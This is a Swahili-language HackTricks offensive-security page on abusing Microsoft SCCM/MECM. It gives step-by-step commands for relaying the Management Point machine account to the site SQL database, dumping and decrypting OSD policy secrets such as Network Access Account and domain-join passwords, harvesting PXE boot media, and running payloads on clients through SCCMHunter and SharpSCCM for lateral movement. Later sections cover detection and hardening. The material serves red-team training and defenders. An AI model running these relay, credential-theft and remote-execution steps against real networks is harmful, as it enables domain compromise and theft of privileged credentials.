# <span class="translation-source-anchor" id="sccm-management-point-ntlm-relay-to-sql--utoaji-wa-siri-za-osd-policy"></span><span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>Matumizi Mabaya ya SCCM / MECM: Siri za Sera na Utekelezaji wa Mteja

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>Kwa kifupi
Kwa kuilazimisha **System Center Configuration Manager (SCCM) Management Point (MP)** ijithibitishe kupitia SMB/RPC na **ku-relay** akaunti hiyo ya mashine ya NTLM hadi kwenye **hifadhidata ya tovuti (MSSQL)**, unapata haki za `smsdbrole_MP` / `smsdbrole_MPUserSvc`. Majukumu haya hukuruhusu kuita seti ya taratibu zilizohifadhiwa zinazofichua blob za sera za **Usambazaji wa Mfumo wa Uendeshaji (OSD)** (vitambulisho vya Akaunti ya Ufikiaji wa Mtandao, vigeu vya Task-Sequence, n.k.). Blob hizo zimesimbwa kwa hex/kuwekewa usimbaji fiche, lakini zinaweza kusimbuliwa na kufunguliwa kwa usimbaji fiche kwa kutumia **PXEthief**, na hivyo kutoa siri zilizo katika maandishi ya kawaida.<sup>[[2]](#references)</sup>

Mlolongo wa jumla:
1. Gundua MP na hifadhidata ya tovuti ↦ endpoint ya HTTP isiyohitaji uthibitishaji `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. Anzisha `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. Ilazimishe MP kwa kutumia **PetitPotam**, PrinterBug, DFSCoerce, n.k.
4. Kupitia proksi ya SOCKS, unganisha kwa kutumia `mssqlclient.py -windows-auth` kama akaunti ya **<DOMAIN>\\<MP-host>$** iliyofanyiwa relay.
5. Tekeleza:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (au `MP_GetPolicyBodyAfterAuthorization`)
6. Ondoa BOM ya `0xFFFE`, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

Siri kama vile `OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password`, n.k. hurejeshwa bila kugusa PXE au wateja.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-kuhesabu-endpoints-za-mp-zisizohitaji-authentication"></span><span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. Kuhesabu endpoint za MP zisizohitaji uthibitishaji
Kiendelezi cha ISAPI cha MP, **GetAuth.dll**, hufichua vigezo kadhaa ambavyo havihitaji uthibitishaji (isipokuwa tovuti iwe PKI pekee):<sup>[[1]](#references)</sup>

| Kigezo | Kusudi |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | Hurejesha ufunguo wa umma wa cheti cha kusaini tovuti + GUID za vifaa vya *x86* / *x64* vya **All Unknown Computers**. |
| `MPLIST` | Huorodhesha kila Management-Point katika tovuti. |
| `SITESIGNCERT` | Hurejesha cheti cha kusaini cha Primary-Site (tambua seva ya tovuti bila LDAP). |

Pata GUID zitakazotumika kama **clientID** kwa maswali ya baadaye ya DB:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="relay-akaunti-ya-mashine-ya-mp-kwenda-mssql"></span><span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. Fanya relay ya akaunti ya mashine ya MP hadi MSSQL
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
Coercion inapoanzishwa, unapaswa kuona kitu kama hiki:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-tambua-osd-policies-kupitia-stored-procedures"></span><span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. Tambua sera za OSD kupitia taratibu zilizohifadhiwa
Unganisha kupitia proksi ya SOCKS (porti 1080 kwa chaguomsingi):<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
Badili hadi hifadhidata ya **CM_<SiteCode>** (tumia msimbo wa tovuti wenye tarakimu 3, kwa mfano `CM_001`).

### <span class="translation-source-anchor" id="31--pata-guid-za-unknown-computer-hiari"></span><span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1 Tafuta GUID za kompyuta zisizojulikana (hiari)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--orodhesha-sera-zilizogawiwa"></span><span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  Orodhesha sera zilizopewa
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
Kila safu ina `PolicyAssignmentID`,`Body` (hex), `PolicyID`, `PolicyVersion`.

Zingatia sera:
* **NAAConfig**  – vitambulisho vya akaunti ya Network Access Account
* **TS_Sequence** – vigeu vya Task Sequence (OSDJoinAccount/Password)
* **CollectionSettings** – Inaweza kuwa na akaunti za run-as

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  Rejesha maudhui kamili
Ikiwa tayari una `PolicyID` na `PolicyVersion` unaweza kuruka hitaji la clientID kwa kutumia:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> MUHIMU: Katika SSMS ongeza “Idadi ya Juu ya Herufi Zinazopatikana” (>65535) la sivyo blob itakatwa.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-blob"></span><span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. Decode na usimbue blob
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
Mfano wa siri zilizopatikana:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. Majukumu na taratibu za SQL zinazohusika
Baada ya relay, login hupewa majukumu yafuatayo:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

Majukumu haya yanafichua ruhusa nyingi za EXEC; muhimu zinazotumika katika shambulio hili ni:

| Taratibu Zilizohifadhiwa | Kusudi |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | Orodhesha sera zilizotumika kwa `clientID`. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | Rejesha mwili kamili wa sera. |
| `MP_GetListOfMPsInSiteOSD` | Hurejeshwa kupitia njia ya `MPKEYINFORMATIONMEDIA`. |

Unaweza kukagua orodha kamili kwa kutumia:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-uvunaji-wa-pxe-boot-media-sharppxe"></span><span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. Ukusanyaji wa media ya kuwasha ya PXE (SharpPXE)
* **Jibu la PXE kupitia UDP/4011**: tuma ombi la kuwasha la PXE kwa Distribution Point iliyosanidiwa kwa PXE. Jibu la proxyDHCP hufichua njia za kuwasha kama vile `SMSBoot\\x64\\pxe\\variables.dat` (usanidi uliosimbwa kwa njia fiche) na `SMSBoot\\x64\\pxe\\boot.bcd`, pamoja na blob ya hiari ya ufunguo uliosimbwa kwa njia fiche.<sup>[[4]](#references)</sup>
* **Pata vifaa vya kuwasha kupitia TFTP**: tumia njia zilizorejeshwa kupakua `variables.dat` kupitia TFTP (bila uthibitishaji). Faili ni dogo (KB chache) na lina vigeu vya media vilivyosimbwa kwa njia fiche.
* **Fungua usimbaji au vunja**:
  - Ikiwa jibu linajumuisha ufunguo wa kufungua usimbaji, upe **SharpPXE** ili kufungua usimbaji wa `variables.dat` moja kwa moja.
  - Ikiwa hakuna ufunguo uliotolewa (media ya PXE imelindwa kwa nenosiri maalum), SharpPXE hutoa hash ya `$sccm$aes128$...` inayoendana na **Hashcat** kwa ajili ya kuivunja nje ya mtandao. Baada ya kurejesha nenosiri, fungua usimbaji wa faili.
* **Changanua XML iliyofunguliwa usimbaji**: vigeu vya maandishi wazi vina metadata ya upelekaji ya SCCM (**URL ya Management Point**, **Site Code**, GUID za media na vitambulishi vingine). SharpPXE huzichanganua na kuchapisha amri ya **SharpSCCM** iliyo tayari kuendeshwa, ikiwa na vigezo vya GUID/PFX/site vilivyojazwa mapema kwa ajili ya matumizi mabaya yanayofuata.
* **Mahitaji**: ufikivu wa mtandao kwa msikilizaji wa PXE (UDP/4011) na TFTP pekee; hakuna haki za msimamizi wa ndani zinazohitajika.

---

## <span class="translation-source-anchor" id="7-detection--hardening"></span><span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. Utekelezaji wa mteja wa SCCM kwa ajili ya uhamaji wa baadaye

Huu ni **matumizi mabaya ya mamlaka halali ya upelekaji**, si udhaifu wa SCCM usiohitaji uthibitishaji: mhusika anayeendesha shambulio lazima tayari awe na jukumu linaloweza kupeleka programu au kuunda/kuidhinisha hati za mteja (au kudhibiti kijenzi/akaunti yenye haki hizo). Utekelezaji unaotokana na hili unaweza kuendeshwa kama mtumiaji aliyeingia au kama `SYSTEM`, na kufanya control plane ya SCCM iliyoathiriwa kuwa mbinu yenye athari kubwa ya uhamaji wa baadaye.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>Hati za mteja kwa kutumia SCCMHunter

Baada ya kuunganisha kwenye seva ya tovuti kwa kutumia [SCCMHunter](https://github.com/garrettfoster13/sccmhunter), bainisha ID ya rasilimali ya SCCM ya lengwa, ingia katika muktadha wake, kisha tuma hati ya PowerShell. Zana inaweza kuunda, kuidhinisha, kutekeleza, kupata matokeo ya na kuondoa hati ya muda ya SCCM; tovuti zinazokataza mtunzi kuidhinisha hati yake mwenyewe huhitaji vitambulisho tofauti vya idhini.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

Ufuatano wa kawaida upande wa mteja ni `CcmExec.exe -> PowerShell.exe`. Ikiwa hati itaandika kupitia `$env:USERPROFILE` na matokeo yakawekwa chini ya `C:\Windows\System32\config\systemprofile`, muktadha wa utekelezaji uliochaguliwa ulikuwa `SYSTEM`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>Utekelezaji wa programu kwa kutumia SharpSCCM

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM) inaweza kuunda programu/utekelezaji wa muda kwa kifaa na kutekeleza amri, njia ya ndani, au njia ya UNC. `-s` huchagua muktadha wa `SYSTEM`; bila hiyo, `exec` hutumia mtumiaji aliyeingia kwa chaguomsingi. Njia hiyo lazima iweze kufikiwa na lengwa/muktadha uliochaguliwa tayari.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

Utekelezaji wa programu una mnyororo tofauti wa michakato na kipengele cha script ya mteja. `CcmExec.exe` hupokea sera na kutumia `CITaskMgr.dll` kuwasilisha ombi la ndani la WMI la asynchronous; `WmiPrvSE.exe` ambayo tayari inaendeshwa na kupangisha mtoa huduma wa SCCM ndiyo huunda mchakato. Kwa hiyo, kigunduzi kinachotafuta tu `CcmExec.exe -> PowerShell.exe` hukosa utekelezaji wa usambazaji wa programu.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

Ombi lina `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid`, na `SessionId`. `AppProvider.dll` husoma ingizo hizo, hutatua deployment synclet, na kufikia `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`; kisha wrapper ya SCCM katika `ccmcore.dll` huunda mchakato. Hii inaeleza kwa nini `WmiPrvSE.exe`, badala ya `CcmExec.exe`, hurekodiwa kuwa mchakato mzazi wa payload.<sup>[[7]](#references)</sup>

> **Dokezo la reverse engineering:** katika mwito wa COM wa biti 64 uliodecompile kama `(**(code **)(*services + 0xc8))(services, ...)`, gawanya offset ya baiti kwa ukubwa wa pointer: `0xc8 / 8 = 25`. Kuweka sloti ya 25 katika `IWbemServices` hutambua `ExecMethodAsync`, ambayo hurudi mara moja huku WMI ikisambaza ombi kwa provider.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>Kufuatilia utekelezaji wa programu na kifurushi

Linganisha **upakiaji wa moduli na uundaji wa michakato**, badala ya kutegemea majina ya michakato mzazi pekee. Ufuatiliaji wa Sysmon Image Load ukiwa umewashwa, tafuta matukio ya `WmiPrvSE.exe` yanayopakia `C:\Windows\CCM\AppProvider.dll`, kisha unganisha `ProcessGuid` ya mchakato huo na matukio ya baadaye ya uundaji wa michakato ambayo `ParentProcessGuid` yake inalingana. Panga picha ya mtoto na mstari wa amri katika vituo vyote: payload inayoonekana kwenye wateja wachache tu inafaa kupewa kipaumbele zaidi kuliko launcher ya kawaida ya deployment. Upungufu wa kutokea ni kanuni ya kukisia, si uthibitisho—deployments halali za mara moja zipo, na mshambuliaji anaweza kusambaza kwa upana.<sup>[[7]](#references)</sup>

Zingatia maeneo haya yasiyoonekana unapoweka baseline:<sup>[[7]](#references)</sup>

- Programu ya x86 inaweza kutoa `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application` badala ya kuwa na programu kama mtoto wa moja kwa moja.
- Deployment ya **kifurushi** inaweza kuruka kabisa `WmiPrvSE.exe`: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- Deployment ya programu inaweza kuzindua PowerShell kimakusudi, na kutoa `WmiPrvSE.exe -> PowerShell.exe`; PowerShell Script Block Logging (event ID `4104`) bado ni muhimu kwa kurejesha maudhui ya script.

Kwenye wateja, kusanya `C:\Windows\CCM\Logs\AppEnforce.log` kwa maelezo ya utekelezaji wa usakinishaji/uondoaji wa programu. Badala yake, `execmgr.log` hurekodi vifurushi na mfuatano wa kazi, kwa hiyo ingiza zote mbili unapofuatilia njia za deployment za programu na vifurushi.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. Ugunduzi na Uimarishaji
1. **Fuatilia miunganisho ya kuingia ya MP** – akaunti yoyote ya kompyuta ya MP inapoingia kutoka IP ambayo si ya host yake ≈ relay.<sup>[[1]](#references)</sup>
2. Washa **Ulinzi Ulioimarishwa kwa Uthibitishaji (EPA)** kwenye hifadhidata ya tovuti (`PREVENT-14`).
3. Zima NTLM isiyotumika, lazimisha kusainiwa kwa SMB, zuia RPC (
   hatua zilezile za kupunguza hatari zinazotumika dhidi ya `PetitPotam`/`PrinterBug`).
4. Imarisha mawasiliano ya MP ↔ DB kwa kutumia IPSec / mutual-TLS.
5. **Punguza ufikiaji wa PXE** – zuia UDP/4011 na TFTP kwenye VLAN zinazoaminika, hitaji nywila za PXE, na toa tahadhari kuhusu upakuaji wa TFTP wa `SMSBoot\\*\\pxe\\variables.dat`.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>Tazama pia
* Misingi ya NTLM relay:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* Matumizi mabaya ya MSSQL na unyonyaji baada ya kuingia:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Marejeleo
- [1] [Ningependa Kuzungumza na Meneja Wako: Kuiba Siri kwa Kutumia Management Point Relay](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Meneja wa Usanidi Mbaya – ELEVATE-4 na ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- [7] [Kufichua Utekelezaji wa Programu za SCCM](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [Mbinu ya IWbemServices::ExecMethodAsync](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [Marejeleo ya faili za kumbukumbu - Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
